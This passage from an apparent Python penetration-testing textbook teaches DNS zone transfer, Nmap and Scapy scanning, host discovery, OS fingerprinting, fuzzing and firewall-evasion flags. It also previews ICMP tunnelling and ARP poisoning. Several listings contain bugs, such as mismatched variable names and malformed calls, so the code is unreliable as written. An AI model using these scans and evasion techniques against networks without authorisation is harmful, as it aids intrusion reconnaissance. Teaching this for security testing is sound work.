We imported dns.resolver which handles all the DNS queries and records. We also imported colorama for the colored results. In line 4, we printed an example used on the terminal. In line 5, we took the domain name as input from the user. From lines 6 to 9, we used the query method to gather information about all the existing records for the domain. From lines 10 to 25, we used the for loop to print out every record in a differently colored result. When we run our DNS records script, as shown in the following figure, it will give us all record types for the domain we have provided:

![](images/Figure_4.28.png)

Figure 4.28: Script execution scan for DNS records

In the following figure, we will learn how to zone transfer from a server and print all stored names:

![](images/Figure_4.29.png)

Figure 4.29: Script conduct DNS zone transfer

As seen in the preceding code, we used the dns.query and dns.zone methods. In lines 4 and 5, we mentioned the domain and the primary server. In line 7, we used xfr to check zone transfer for both server and the domain and print out the result as text. When we run our script, the result will be as follows:

![](images/Figure_4.30.png)

Figure 4.30: Script execution conduct DNS zone transfer

As seen in [Figure 4.30](#ch04.xhtml_fig4-30), our script was able to conduct the DSN zone transfer successfully.

[Conclusion](#contents.xhtml_sc2_147a)

In this chapter, we started by reading about how communication works between the client and server and how the communication works under the OSI 7 layers. Then we were introduced to the ethernet networks and dug deeper into Ethernet frames architecture, clarifying every element inside the frames. Also, we learned about IP, TCP, and UDP packet architecture and the differences between them, which led us to learn about the three-way handshake and four-way handshake that are used in wireless networks. Later, we moved on to the practical part, starting from understating the socket library, the way to create port scanners and service banner grabbing and ending with how to identify live hosts inside the network using various methods. Finally, we learned how the DNS worked and familiarized ourselves with DNS record types, which allowed us to understand the way a Python script, which can apply for DNS zone transfer and gather all records for any domain of our choice, is created.

In the next chapter, you will learn how to use Nmap through different methods and use our understanding to create a Python script using the Nmap module and adding scanning methods of your choice. Also, we will learn what Scapy is and how to use it to discover live hosts inside internal networks. Besides, you will learn how to create Python scripts to discover live hosts using different methods like (ARP – ICMP – SYN – ACK - UDP) and be able to create scripts that perform traceroute and port scanning using Scapy. By the last part of the next chapter, you will understand more information about ICMP and ARP packet headers, which will give you a lead in the practical part, which is creating and building a custom packet (such as hiding data inside ICMP packet and conducting ARP poisoning attack using Scapy).

[General questions](#contents.xhtml_sc2_148a)

1.  Layer 6 (Presentation): The layer which produces data and the one with which the end-user interacts. True/false
2.  In Ethernet frames architecture, (Type) tells that the next byte will begin with destination MAC. True/false
3.  FIN flag: This means resetting the connection. True/false
4.  Group Temporal Key (GTK): This is used to encrypt all broadcasts and multicasts between the access point and multiple client devices. True/false
5.  NS record refers to a domain or sub-domain to another domain. True/false

[Programming questions](#contents.xhtml_sc2_149a)

1.  socket.gethostname(), its function is returning the host-name. True/false
2.  socket.SOCK_STREAM is the default protocol for UDP. True/false
3.  sh module gives the ability to write shell scripts in Python. True/false
4.  dns.resolver allows us to apply for zone transfer. True/false

[Programming challenge](#contents.xhtml_sc2_150a)

Create a Python script that can gather all DNS records for any domain, along with checking for zone transfer and PTR records.

[Answers](#contents.xhtml_sc3_151a)

General questions:

1.  False
2.  False
3.  False
4.  True
5.  False

Programming questions:

1.  True
2.  False
3.  True
4.  False

Join our book’s Discord space

Join the book’s Discord Workspace for Latest updates, Offers, Tech happenings around the world, New Release and Sessions with the Authors:

**[https://discord.bpbonline.com](https://discord.bpbonline.com)**

![](images/fm1.png)

# [CHAPTER 5Python Network Modules and Nmap](#contents.xhtml_ch05a)

[Introduction](#contents.xhtml_sc2_152a)

In [Chapter 4](#ch04.xhtml) Python Services Identifications: Ports and Banner, we learned how to create a port scanner, identify banner grabbing, and discover live hosts using the socket library. In this chapter, we will learn how to use Nmap and create an advanced port scanner, perform advanced network reconnaissance using a Python module such as Scapy and Nmap library, and build a packet from scratch using Scapy.

[Structure](#contents.xhtml_sc2_153a)

In this chapter, we will cover the following topics:

*   Python Nmap
*   Python network modules
*   Understanding Scapy
*   Network discovery with Scapy
*   Fuzz method
*   TCP SYN–ACK ping methods
*   ARP ping method
*   Scapy UDP ping
*   Scapy traceroute
*   Scapy port scanner
*   ICMP packet header

[Objectives](#contents.xhtml_sc2_154a)

By the end of this chapter, you will learn how to use Nmap through different methods and how to create a Python script using the Nmap module-adding methods of your choice. You will understand what Scapy is and how to use it to discover live hosts inside internal networks. You will learn how to create Python scripts to discover live hosts using different methods such as (ARP–ICMP–SYN–ACK-UDP) and to create scripts that perform traceroute and port scanning using Scapy. You will gain more information about ICMP and ARP packet headers which will give you a lead in the practical part, which is about creating and building a custom packet (such as hiding data inside an ICMP packet and conducting the ARP poisoning attack using Scapy).

[Python Nmap](#contents.xhtml_sc2_155a)

Nmap is one of the most famous port discovery and service identification tools. It also has many features that perform brute force attacks and vulnerability identification. In the process of learning how to use the Nmap Python module, we will familiarize you with Nmap commands, how to perform port scanning based on flags, and how to bypass firewalls.

We have already learned from the previous chapter that each TCP packet buffer has control bits on its memory, such as (ACK, SYN, FIN, PSH, and URG). We also learned that scanning for open ports using ICMP echo requests has become ineffective nowadays, like the modern network configurations and security devices implemented inside the network block, such as ICMP ping requests or the packet being filtered. The best method in use today is to perform an SYN scan request, as it does not perform a complete three-way handshake. For example, if we scan the target host blocking ICMP, the result will be as follows:

*   To block an ICMP request in the Linux environment:

    echo "1" >/proc/sys/net/ipv4/icmp_echo_ignore_all

Note: Only SU privilege can run this command.

*   The command -sn refers to the ICMP ECHO scan:

![](images/Figure_5.1.png)

Figure 5.1: Nmap ICMP ECHO scan

However, if we use the SYN flag scan, the result will be as follows:

Command: nmap -sS<target host>

![](images/Figure_5.2.png)

Figure 5.2: Nmap SYN scan

As we can see in the preceding figure, we cannot rely on the ICMP ECHO scan to determine if ports are open or closed; the idea of using an SYN flag scan is to stay as stealthy as possible. In addition, we do not send the ACK flag to avoid being noisy on the network. Besides, many modern firewall configurations detect malicious SYN packets. So we can use XMAS or NULL scan, which is the type of scan that holds FIN | PSH | URG Flags:

if we get no response, this means that the port is open; while if the port sends an RST flag to us, that means the port is closed.

Let us see how to use Nmap’s different scanning methods before using the Nmap Python library to create our scanning scripts. The default scanning method for Nmap is as follows:

Nmap <target host>: For scanning an entire range, we use Nmap 192.168.0.0/24, but if we want to scan a limited number of IPs, we can use Nmap 192.168.0.12-20. The default scanning for TCP is noisy on the network, and modern network devices and security solutions can easily detect a running port scanner and block the traffic, but Nmap provides many methods to bypass detection and firewalls. For example, if the target host is unable to handle large capabilities, then we use the fragmentation packet (-f) to bypass the firewall, Nmap -f <target host>. The fragmentation packet splits the request into small segments of the IP packet. We can use (-ff) for further breaking.

Another technique can be used, which is changing the size of the maximum transmission unit (MTU). TCP uses the MTU to set the maximum size of every packet in any transmission. Since the MTU size is usually measured in bytes, Nmap has the option to change the MTU size, and it should be multiplied by 16\. So, Nmap will create a packet that has the MTU custom size, which confuses the firewall. Command: Nmap --mtu 24 <target host>.

[SYN scanning method](#contents.xhtml_sc3_156a)

There are various methods to bypass detection, but let us learn about the most popular scanning methods currently used by penetration testers. One of the most frequently used methods is the SYN scan which is a scan that opens half the connection (that is, the target host will not receive an ACK). SYN scan is frequently used as it is faster and does not cause noise in the network:

Nmap -sS -v <target host>

-v option stands for verbose mode. This option increases the verbosity level, making Nmap provide more detailed information about the scan it performs.

[ACK scanning method](#contents.xhtml_sc3_157a)

Another scanning method that is used is the ACK scan. It is used when we do not get any results from a full TCP scan or SYN scan and if there is an active firewall on the remote host.

Some firewalls deal with the ACK requests as if it is a response to SYN packet and so it may provide some data, which should occur if we open TCP DUMP and monitor the traffic:

Nmap -sA -v <target host>

[UDP scanning method](#contents.xhtml_sc3_158a)

UDP scan also provides a lot of information about the target host that leads to target compromise due to network misconfigurations. The default command for the UDP scan is Nmap -sU -sV<target host>. The UDP scan takes time to get a result; hence, we can combine both TCP and UDP through the following command:

sudoNmap -PN -sS -sU -T4 192.168.0.100

Nmap also has an NSE script that bypasses firewalls, but most of the time, the NSE gives us many false positives. Nmap can increase the scanning speed using (-T 1,2,3,4,5); 5 is the most aggressive scan. We can save our scanning results by using -oX output.xml:

sudoNmap -oX output.xml www.target.com or IP address

[Python network modules](#contents.xhtml_sc2_159a)

Python Nmap is a Python library that helps us to use the Nmap port scanner. It allows us to manipulate the Nmap results. We can install Nmap and run the following:

sudo apt-get install Nmap for Linux

Tip: We can download Nmap for Windows from the following link [https://Nmap.org/download.html](https://nmap.org/download.html):

We can run and import the Nmap module in our Python interpreter, as shown in the following figure:

![](images/Figure_5.3.png)

Figure 5.3: Python 3 interpreter

In [Figure 5.3](#ch05.xhtml_fig5-3), we imported our Nmap module. In the second line, we used Nmap.PortScanner() to scan the ports in the given addresses. In the third line, we put our private IP and the required port, and so the results were returned to us as a dictionary. If we can easily get the Nmap command line of the third line by using the ports.command.line() method, we should get the following results:

![](images/Figure_5.4.png)

Figure 5.4: Python 3 Nmap ports command line

Python Nmap has many methods. The following are some examples:

![](images/Figure_5.5.png)

Figure 5.5: Python 3 Nmap methods

As we can see in the preceding screenshot, the all_protocols() gives us the protocol of the current network that we scanned. The keys() give us all the active ports that have been detected within our range. The last one, ports, gives us the status of the port that we mentioned.

Since we have just read about the different Nmap methods, let us use them to create our first port scanner script:

1.  import nmap

3.  addr = input("Enter Target Adresse: ")
4.  print ("port range Ex: 20-443, or Single Port")
5.  portrange = input("Enter port Range: ")
6.  portt = nmap.PortScanner()
7.  portt.scan(addr, portrange)
8.  print(portt.command_line())

10.  for host in portt.all_hosts():
11.  print ("")
12.  print('Scanning in progress')
13.  print('Target Host : {} ({})'.format(host, portt[host].hostname()))
14.  print('State : {}'.format(portt[host].state()))
15.  for proto in portt[host].all_protocols():
16.  print ("")
17.  print('************')
18.  print('Protocol : {}'.format(proto))

20.  lport = portt[host][proto].keys()
21.  for port in lport:
22.  print ('port : {}\tstate : {}'.format(port, portt[host][proto][port]['state']))

As we can see in the above-mentioned code, we imported our Nmap module. In lines 3 to 5, we took the target host and the port as inputs from the user, along with printing how the port format would look like. It is important to print out the usage of your script to make life easier for your script’s users. In line 7, we used the port scanning method. In line 8, we scanned our target hosts and the port range required for scanning. In line 9, we printed out the Nmap command line that reads the scan method call that is equivalent to nmScan.scan('127.0.0.1', '22-555').

In line 11, we used the (for loop) to print the generated results. We used .format with curly braces to reformat strings and print the results in line order. In line 16, we used the for loop again to print the protocol type as (TCP or UDP). From line 21 to line 23, we used the for loop to print the keys to the active ports detected. When we run our script, the result will be as demonstrated in the following screenshot:

![](images/Figure_5.6.png)

Figure 5.6: Script to perform a port scan using Nmap: Execution

As we can see in [Figure 5.6](#ch05.xhtml_fig5-6), the script shows us the status of the open ports; the results are based on the range of the ports we gave to the script. The scanning result we have here is from the syn-ack method, which initiates a full TCP connection. Let us make our script more advanced by including more methods of our choice:

1.  #!/usr/bin/env python3

3.  import nmap
4.  from colorama import Fore, Back, Style
5.  import time
6.  from time import sleep

9.  scanner = nmap.PortScanner()

11.  print ("Custom Automated Nmap Script")

13.  ip_addr = input("Enter Target Host: ")
14.  portrange = input("Enter Port Range: ")

16.  resp = input ("""\nSelect Scan Method:
17.  1) SYN Scan
18.  2) UDP Scan
19.  3) Custom Scan \n»»»)

21.  print ("You have selected option: ", resp)

23.  from tqdm import *
24.  print ("")
25.  print (Fore.CYAN + "Scanning in Progress")
26.  print ("")
27.  for i in tqdm(range(4)):
28.  time.sleep(1)

30.  print ("")

As we can see, at the beginning of our script, we imported the nmap module along with the colorama for colored results and the time module for visual input. In line 9, we used Port.Scanner() to scan our target host. Starting from line 11 to line 14, we took the IP address and the ports range as input. From line 16 to line 21, we printed the choices on the terminal to select a method of our choice. In line 23, we imported the tqdm module, which is a visual progress meter, as part of the design, and we mentioned range four, which means complete the meter in 4 jumps- with a 1-second interval between every jump:

31.  if resp == '1':
32.  scanner.scan(ip_addr, portrange, '-vvv -sS -T4')
33.  print (Fore.RED + 'Info: ', scanner.scaninfo())
34.  print ("IP Status: ", scanner[ip_addr].state())
35.  for proto in scanner[ip_addr].all_protocols():
36.  print ("")
37.  print('******************************')
38.  print('Protocol : {}'.format(proto))
39.  lport = scanner[ip_addr][proto].keys()
40.  for port in lport:
41.  print (Fore.GREEN + 'port : {}\tstate : {}'.format(port, scanner[ip_addr][proto][port]['state']))

44.  elif resp == '2':
45.  scanner.scan(ip_addr, portrange, '-vvv -sU -T4')
46.  print (Fore.RED + 'Info: ', scanner.scaninfo())
47.  print ("IP Status: ", scanner[ip_addr].state())
48.  for proto in scanner[ip_addr].all_protocols():
49.  print ("")
50.  print('******************************')
51.  print('Protocol : {}'.format(proto))
52.  lport = scanner[ip_addr][proto].keys()
53.  for port in lport:
54.  print (Fore.GREEN + 'port : {}\tstate : {}'.format(port, scanner[ip_addr][proto][port]['state']))

56.  elif resp == '3':
57.  scanner.scan(ip_addr, portrange, '-vvv -sW -ff -T4')
58.  print (Fore.RED + 'Info: ', scanner.scaninfo())
59.  print ("IP Status: ", scanner[ip_addr].state())
60.  for proto in scanner[ip_addr].all_protocols():
61.  print ("")
62.  print('******************************')
63.  print('Protocol : {}'.format(proto))
64.  lport = scanner[ip_addr][proto].keys()
65.  for port in lport:
66.  print (Fore.GREEN + 'port : {}\tstate : {}'.format(port, scanner[ip_addr][proto][port]['state']))

As we can see in the second part of our script, we used the if condition in line 32 since we have to choose between the three methods; we can add more methods of our choice. If we choose method one, which is the SYN scan, it will execute the Nmap command of the SYN scan in line 33. In line 34, we used the scan.info() method to print all the information used above at the beginning of the script, such as the scanning methods and ports range, all in one line. In line 48, we printed the state of the host: Whether it is up or down. We used the for loop to print the discovered ports and used .format to print them in order. In the rest of the code, we used the elif condition for other methods like UDP or window scan, which are the same code; we only changed the Nmap command line.

When we execute our script, the results will be as shown in the following screenshot:

![](images/Figure_5.7.png)

Figure 5.7: Script to perform a port scan using different method: Execution

As we saw in [Figure 5.7](#ch05.xhtml_fig5-7), our script was able to perform port scanning using the SYN method scan and identify the open port on the live hosts.

[Understanding Scapy](#contents.xhtml_sc2_160a)

What is Scapy? When it comes to using networking tools, there are some limitations. For example, penetration testers will not be able to use functions that the author of the tool did not imagine; these internet tools were written for specific goals, and we cannot deviate much from them. For instance, an ARP Cache Poisoning software will not let us use double 802.1q encapsulation. We can try to find a program that can send the ICMP packet with padding (We said padding, not a payload). As penetration testers, there is a new need every time that requires building a new tool:

tar –xzvfscapy-python3-0.26.tar.gz

cd scapy-python3-0.26

sudo python3 setup.py install

Note: We can download SCAPY 3 from https://pypi.org/project/scapy-python3/#files and install it.

In addition, sometimes, the tools can be confusing in terms of decoding and interpreting. On the one hand, machines are good at decoding, which is good for us - the penetration testers. On the other hand, those tools sometimes miss some important information. For example, the program will send you a response saying, The port is open instead of I received an SYN-ACK. It can be good for beginners, but for someone who wants to know what the tool is missing, we end up using tcpdump–xX.

In addition, the existing tools give information that is enough and sufficient from the author’s perspective, while it is incomplete. For example: Do you know a tool that provides you with results for ethernet padding?

Thus, Scapy comes to overcome such limitations. It enables you to build the packet exactly the way you want; it gives you the chance to put any desirable value in any field of choice. Scapy is generally a very powerful packet program that can decode packets, capture them, and match packet requests and replies. It handles many tasks, such as scanning, probing, attacks, tracing, and network discovery. Let us get more practical and start to run Scapy by typing in the terminal scapy, and it will open Scapy interpreter as shown in the following figure:

![](images/Figure_5.8.png)

Figure 5.8: Scapy interpreter

We can see all the Scapy commands through lsc(). We can edit and change the Scapy configuration through conf:

![](images/Figure_5.9.png)

Figure 5.9: Scapy configuration

We can also see the purpose of any command or function in Scapy through the help (command name). For example, help(bind_layers):

![](images/Figure_5.10.png)

Figure 5.10: Scapy function help

If we have a pcap file and want to read it by using Scapy, we will use Wireshark to capture some packets by opening some websites and saving them as a pcap file. We can read the pcap files from the Scapy interpreter by using rdpcap and mentioning the pcap file path location. This is illustrated in the following figure:

![](images/Figure_5.11.png)

Figure 5.11: Scapy rdpcap: Reading the PCAP file

We used len(a) to get the numbers inside the pcap file (925 packets):

![](images/Figure_5.12.png)

Figure 5.12: Scapy rdpcap: Showing packets numbers in every protocol

Also, we get the numbers of TCP, UDP, and ICMP packets. But we are going to further discuss how to inspect packets in [Chapter 6](#ch06.xhtml), Network Monitoring with Python.

[Network discovery with Scapy](#contents.xhtml_sc2_161a)

The purpose behind network reconnaissance is to decrease the IP ranges into active and interesting hosts since port scanning can be noisy, so the chance of getting caught by the intrusion detection system (IDS) gets bigger. As mentioned before, Scapy is like no other tool; when requests are made, the responses are provided, which gives the penetration testers all the information they need, as Scapy provides complete and raw data.

There are different methods to check live hosts inside a network. Let us start with the ICMP method:

![](images/Figure_5.13.png)

Figure 5.13: Scapy IP object characteristics

In the preceding figure, the first object we want to assign is an IP, so we type IP(). Then we want to assign the IP object to a variable. We can see the object’s characteristics by typing ip.display(), showing the IP version, Time to Live (TTL), which is pointed to the number of hops or time that packet is set to exist inside a network before being discarded by a router, source, destination IP, and other characteristics. All the values inside the object can be changed by setting a new value by typing value characteristics. An example is provided in the following screenshot:

![](images/Figure_5.14.png)

Figure 5.14: Scapy changing IP values

We changed the destination IP by mentioning value characteristics ip.dst = "192.168.0.118". As we can see, when we typed ip.display(), the destination IP was updated, and the source IP was automatically updated.

Note: Scapy will use the default values for all packet fields if we do not edit those fields.

* IP source is updated based on the routing table.

* The source MAC address is chosen based on the output interface.

* Both the Ethernet type and IP protocol are selected by the upper layer.

We can view all the IP default values by typing ls (IP):

![](images/Figure_5.15.png)

Figure 5.15: Scapy IP default values

[Figure 5.15](#ch05.xhtml_fig5-15) shows the IP default values, and we can change any value of our choice:

![](images/Figure_5.16.png)

Figure 5.16: Scapy ICMP object

In [Figure 5.16](#ch05.xhtml_fig5-16), we created an ICMP object and assigned it to the ping variable by typing ping = ICMP() and then showing the object’s characteristics by typing ping.display(); as we can see by default, it is an ECHO request. Then we sent the packet with sr1 with ip and ping, which means sent and received one packet. We can see the results of the reply of the packet we have sent by typing windows.display() as shown in the following screenshot:

![](images/Figure_5.17.png)

Figure 5.17: Scapy Windows packet display

As we can see in the reply to the results, it is an ECHO-reply. Also, we should notice that the ttl value is 128, which indicates that the target machine is a Windows machine. MACOS machine has 60 or 64 ttl values. Now let us send a packet to a Linux machine and see the differences:

![](images/Figure_5.18.png)

Figure 5.18: Scapy Linux packet display

As we can see in [Figure 5.18](#ch05.xhtml_fig5-18), we changed our destination IP to be pointing to our Linux machine, and after showing the packet display, we noticed that the ttl value has changed to 64; as the Windows machine ttl time starts with 128, while Linux machine value starts with 64. This is one of the simplest ways to fingerprint an operating system inside a network. So, let us create a simple Python script that fingerprints and identifies operating systems; whether they are Windows-based or Linux-based:

1.  from scapy.all import *

3.  ans = input("Enter target IP? : ")

5.  ip = IP()
6.  ping = ICMP()
7.  ip.dst = ans
8.  replay = sr1(ip/ping)
9.  if reply.ttl < 65:
10.  os = "Linux"
11.  else:
12.  os = "Windows"

14.  print ("Opreating System is: " + os)

In the first line, we imported the names from the Scapy module. In the third line, we took the user’s input. In lines 5 and 6, we wrote the IP and ICMP objects. In line 7, we set the destination IP to be taken from the result variable. In line 8, we wrote sr1 to send one packet. In line 9, we used the if condition: if the ttl value from the packet reply is less than 65, it will return the answer as Linux; if the value is bigger than 65, then the target system is Windows. We can see this in the following screenshot after the script execution:

![](images/Figure_5.19.png)

Figure 5.19: Scapy script to identify the OS type: Execution

The ICMP ping method is considered one of the early methods that penetration testers use when they identify live hosts of an internal network. So, let us create a simple Scapy script using the ICMP method to identify live hosts:

1.  #!/usr/bin/env python3

3.  import sys
4.  from scapy.all import *

6.  print("pinging the target host....")
7.  target = sys.argv[1]
8.  icmp = IP(dst=target)/ICMP()

10.  recv = sr1(icmp,timeout=10)
11.  if recv == None:
12.  print("This host is down")
13.  else:
14.  print("This host is up")

In the above script, we imported the functions of the Scapy module and the sys module that deals with Python’s run-time environment. In line 6, we printed in the terminal the script’s function. In line 7, we set the target variable to sys.argv[1] so we could take the IP input for the user. In line 8, we set the icmp variable to the destination IP and used the ICMP method.

In line 10, we set the timeout to 10; we can modify the timeout to our choice. In lines 11 to 14, we used IF else; so, if we did not receive any response, then the target IP is dead; otherwise, the target IP is live:

![](images/Figure_5.20.png)

Figure 5.20: Scapy script to identify live hosts: ICMP

As we see in [Figure 5.20](#ch05.xhtml_fig5-20), we ran the script and put the destination IP; once it received a response, it returned the result the IP is Live, but the other IP returned nothing, indicating that it is dead.

[Fuzz method](#contents.xhtml_sc2_162a)

In Scapy, the fuzz() function is used to create fuzzy packets for testing purposes. This means it generates packets with random payloads and values, which is useful for testing network protocols, services, and software for handling unexpected or malformed data. The idea is to see how systems react to non-standard or unexpected input, potentially revealing bugs, vulnerabilities, or unusual behaviors.

To use the fuzz() function in Scapy, you first need to have Scapy installed and imported in your Python environment. Here is a basic example to demonstrate how to use the fuzz() function with Scapy:

![](images/Figure_5.21.png)

Figure 5.21: Scapy: Fuzz method

In [Figure 5.21](#ch05.xhtml_fig5-21) we import everything from the scapy.all module. We create a basic packet targeting IP 192.168.1.1 with a TCP layer on top. This packet is intended to be a simple example; in practice, you could construct any type of packet supported by Scapy. We then call fuzz(packet) to generate a fuzzy version of our original packet. This means that the values and payloads within the packet could be replaced with random data. Finally, we send the fuzzy packet using Scapy’s send() function.

The fuzz() function can be applied to any layer or packet definition in Scapy to create random variations. This is particularly useful in penetration testing or software testing scenarios where you want to evaluate how well a system can handle malformed or unexpected input.

Keep in mind that using fuzzy testing can generate a lot of network traffic and potentially cause unexpected behavior in network services or devices. It should be used responsibly and ethically, preferably in a controlled testing environment.

[TCP SYN–ACK ping methods](#contents.xhtml_sc2_163a)

There are many other methods that Scapy provides to identify live hosts for internal and external networks. As penetration testers, you are going to come across many companies or networks that disable the ICMP method. So, here comes the importance of using other methods, such as SYN and ACK ping methods. Let us have a hands-on approach to these methods. The first method we are going to use is TCP SYN Ping:

1.  from scapy.all import *

3.  ans,unans=sr( IP(dst="192.168.79.1")/TCP(dport=80, flags="S") )
4.  ans.summary(lambda s_r: S_r[1].sprintf("%IP.src%, is Up"))

As we can see here, we imported all names from the Scapy module. In line 3, we used ans,unans, which represent the send and receive functions, as they are the heart of Scapy. The first one is the list of couples (packet sent, answer), while the second one is the list of the unanswered packets. In line 3, we put the target IP that sends an empty TCP packet with SYN bit to port 80; if we receive SYN/ACK or RST, this indicates that the target machine is up and running. After script execution, we got the response in the following screenshot:

![](images/Figure_5.22.png)

Figure 5.22: Scapy script send TCP SYN ping: Execution

We can change the method by changing the flag. For example, if we want to conduct TCP ACK ping, we change the flag from "S" to "A", as the following screenshot, which again sends a TCP packet with ACK bit set; but the difference here is that we will get a different response, as if we send an ACK packet, an RST in the response will indicate the target running machines:

1.  from scapy.all import *

3.  ans,unans=sr( IP(dst="192.168.79.6")/TCP(dport=80, flags="A") )
4.  ans.summary(lambda s_r: S_r[1].sprintf("%IP.src%, is Up"))

Note: Nowadays, stateless firewalls will not filter unsolicited ACK packets, but it is better to use both SYN and ACK techniques.

[ARP ping method](#contents.xhtml_sc2_164a)

The ARP ping is conducted if we want to discover live hosts inside an internal network or LAN. ARP is considered faster and more reliable as it operates on layer 2, just by using ARP. ARP is the backbone for any layer 2 communication. Note that ARP does not exist in IPv6. Scapy has a built-in function to perform the ARP scan on our network. Let us create a simple ARP scanner:

1.  from scapy.all import *

3.  ans,unans = srp(Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst="192.168.0.0/24"), timeout=2)
4.  ans.summary(lambda s_r: S_r[1].sprintf("%Ether.src% %ARP.psrc%") )

We have imported the names in Scapy. We already know that the src() function is for sending packets and receiving responses. In the third line with the srp() function, which does the same in layer 2 packets like (Ethernet, 802.3, and so on), we mentioned # ff:ff:ff:ff:ff:ff MAC address that indicates broadcasting, we set 2 seconds as timeout, and finally- still in line 3- we printed out the live clients with their MAC addresses as the following screenshot:

![](images/Figure_5.23.png)

Figure 5.23: Scapy script ARP scanner: Execution

For better-looking, colorful results on the terminal, we used the colorama module and selected a different color for MAC, IP’s as we see in lines 8 and 9:

1.  from scapy.all import *
2.  import colorama
3.  from colorama import Fore, Back, Style

5.  target = input("Enter Target Range: ")

7.  ans,unans = srp(Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=target),timeout=2)
8.  MM = (Fore.CYAN + "MAC: %Ether.src% ")
9.  IP = (Fore.GREEN + "IP:%ARP.psrc%")
10.  ans.summary(lambda s_r: s_r[1].sprintf(Fore.RED + "Live Hosts: " + MM + IP) )

When we run our script, the output will be as in the following screenshot:

![](images/Figure_5.24.png)

Figure 5.24: Scapy script ARP scanner: Code design - Execution

Since we are now able to identify live hosts through ARP, let us use the UDP ping method.

[Scapy UDP ping](#contents.xhtml_sc2_165a)

If the preceding ping methods do not work, try using the UDP ping method, which will produce unreachable ICMP port errors from our live hosts. In that case, we choose any port that is most probably closed, like port 0, 1 or 2:

1.  from scapy.all import *

3.  ans,unans = sr(dst(dst="192.168.*.100.128")/UDP(dport=1) )
4.  ans.summary(lambda s_r: s_r[1].sprintf(%IP.src% is UP") )

As we can see from the above code, we imported the Scapy modules. Next, we selected the last octet of the required IP range to be from 100 to 128. Then we chose port 1 as most probably closed. When we execute the script, it will give us the following results:

![](images/Figure_5.25.png)

Figure 5.25: Scapy UDP ping: Execution

As we can see in [Figure 5.25](#ch05.xhtml_fig5-25), we have sent packets using the UDP method and we received four answers, and the target IP is up.

[Scapy traceroute](#contents.xhtml_sc2_166a)

When it comes to traceroute, Scapy is powerful at creating traceroute packets but let us first understand the concept behind Traceroute. When you send packets, every packet has a ttl attribute which stands for Time-To-Live. It is a technique that lists the routers that the packet goes through them to reach the target machine. When a machine receives an IP packet, it decreases the ttl attribute by 1 and then passes it on. It ensures the packets do not get into infinite loops.

If the packet’s ttl runs out before it replies, the target machine will send an ICMP packet with a failed message. Scapy has a built-in function for traceroute as shown in the following figure:

![](images/Figure_5.26.png)

Figure 5.26: Scapy built-in traceroute

The most known traceroute tools send packets with a certain TTL value and then wait for the reply before sending the next packet that could slow down the whole process; especially when there is a network node that is not responsive. We send a standard ICMP traceroute. We send all the probes simultaneously and send the TTL 30 packets which can reach any node on the internet:

![](images/Figure_5.27.png)

Figure 5.27: Scapy ICMP traceroute

As we can see in [Figure 5.27](#ch05.xhtml_fig5-27), we tracerouted an internet root IP. We received all probe requests by printing the results using ans.summary. We can get the same result by using TCP SYN traceroute through port 53 as the following screenshot:

![](images/Figure_5.28.png)

Figure 5.28: Scapy TCP SYN traceroute

We can conduct the DNS traceroute by sending a complete packet in 14 parameters of the traceroute function, as shown in the following figure:

![](images/Figure_5.29.png)

Figure 5.29: Scapy DNS traceroute

Scapy can also be used for performing different DNS requests such as finding IPv4 for a hostname:

![](images/Figure_5.30.png)

Figure 5.30: Scapy IPv4 request

As we can see in [Figure 5.30](#ch05.xhtml_fig5-30), we put 8.8.8.8 (the public DNS server) and user port 53 along with the request to know the "A" record of the domain "yahoo.com". In the second line, we printed the answer:

![](images/Figure_5.31.png)

Figure 5.31: Scapy MX request

As in [Figure 5.31](#ch05.xhtml_fig5-31), we put 8.8.8.8 (the public DNS server) and user port 53 as well as the request to know the MX record of the domain "yahoo.com". In the second and third line, we printed the answers by using the for loop.

[Scapy port scanner](#contents.xhtml_sc2_167a)

Most penetration testers use Nmap to identify open or closed ports. With Scapy, we can create a simple port scanner that can list open services on target hosts. So now, we will create a simple port scanner:

1.  from scapy.all import *

3.  ans,unans = sr(IP(dst=target)/TCP(sport=RandShort()),dport=[22, 445, 80],flags="S"
4.  ans.summary( lambda s_r: s_r[1].sprintf("%TCP.sport% \t %TCP.flags%") )

As we can see in the script above, we imported the functions in the Scapy module. In line 3, we took the target IP that we need to scan from the user. In line 5, we used ans,unans as representatives of the send and receive functions, dstas which takes the IP input from the target variable, and sport which is the source port. In line 3 we have used - RandShort to apply a random source port, and dport, which is the port we want to check, and finally the flag S for SYN scan. In line 4, we used ans.summary to print the result:

![](images/Figure_5.32.png)

Figure 5.32: Scapy port scanner: Execution

Looking at the results above, we can see that the target hosts returned SA or SYN-ACK flags which indicates an open port, while RA indicates a closed port:

1.  from scapy.all import *

3.  target = input("Enter Target IP: ")

5.  ans,unans = sr(IP(dst=target)/TCP(sport=RandShort(),dport=[22, 445, 80],flags="S"))
6.  ans.summary( lfilter = lambda s_r: s_r[1].sprintf("%TCP.flags%") )

If we want to print more advanced results, we should return to line 6, as we replaced the lambda with lfilter and printed the flags:

![](images/Figure_5.33.png)

Figure 5.33: Scapy port scanner: More detailed results

[Figure 5.33](#ch05.xhtml_fig5-33) includes the source IP which is our machine, the random source port, the protocol name, the scan type S, and finally our destination IP that we are testing along with the status of the port.

[Create custom packet](#contents.xhtml_sc2_168a)

Since we are now capable of creating scripts that perform network discovery operations, pinging with different methods, and port scanning, we will move to a more advanced level. Through this next step, we can create custom packets manipulating any field in the packet itself. Before we get into the practical part, we need to know more about the architecture and packet flags.

In [Chapter 4](#ch04.xhtml), Python Services Identifications - Ports and Banner, we learned about TCP, IP and UDP packet architecture, so we will expand our knowledge of the ICMP and ARP packets header to be able to manipulate our packets using Scapy.

[ICMP packet header](#contents.xhtml_sc2_169a)

We can consider ICMP as a means for error control messages that come within the IP; we can say it is integrated with the IP. ICMP messages give you an idea of what is happening when things go wrong. Refer to the following figure:

![](images/Figure_5.34.png)

Figure 5.34: ICMP packet header

Each ICMP packet or message has its format and is a different protocol. You need to be simply aware of this fact when dealing with firewalls. Blocking an ICMP ping request does not mean that you are blocking the ICMP ping response and the reason behind blocking ICMP by organizations is to prevent attacks conducted by attackers like Smurf Attack.

Understating an ICMP header structure is important for the penetration testers and red teamers, as many routers will only look at the ICMP header, which only includes the TCP or UDP header that might be behind the ICMP data. So, a normal packet with a lot of payload or data would pass if it has the ICMP section on it; that we call ICMP tunnelling. The ICMP message structure differs based on the ICMP message type.

The first 8 bit which is (ICMP type) is to identify the type of ICMP message and each type uses the second 8 bit (ICMP Code) differently. ICMP content may contain identification along with a sequence number. It also contains other information like IP addresses, subnet mask, and so on. This depends on the type of message.

Here are some examples of the message types and codes:

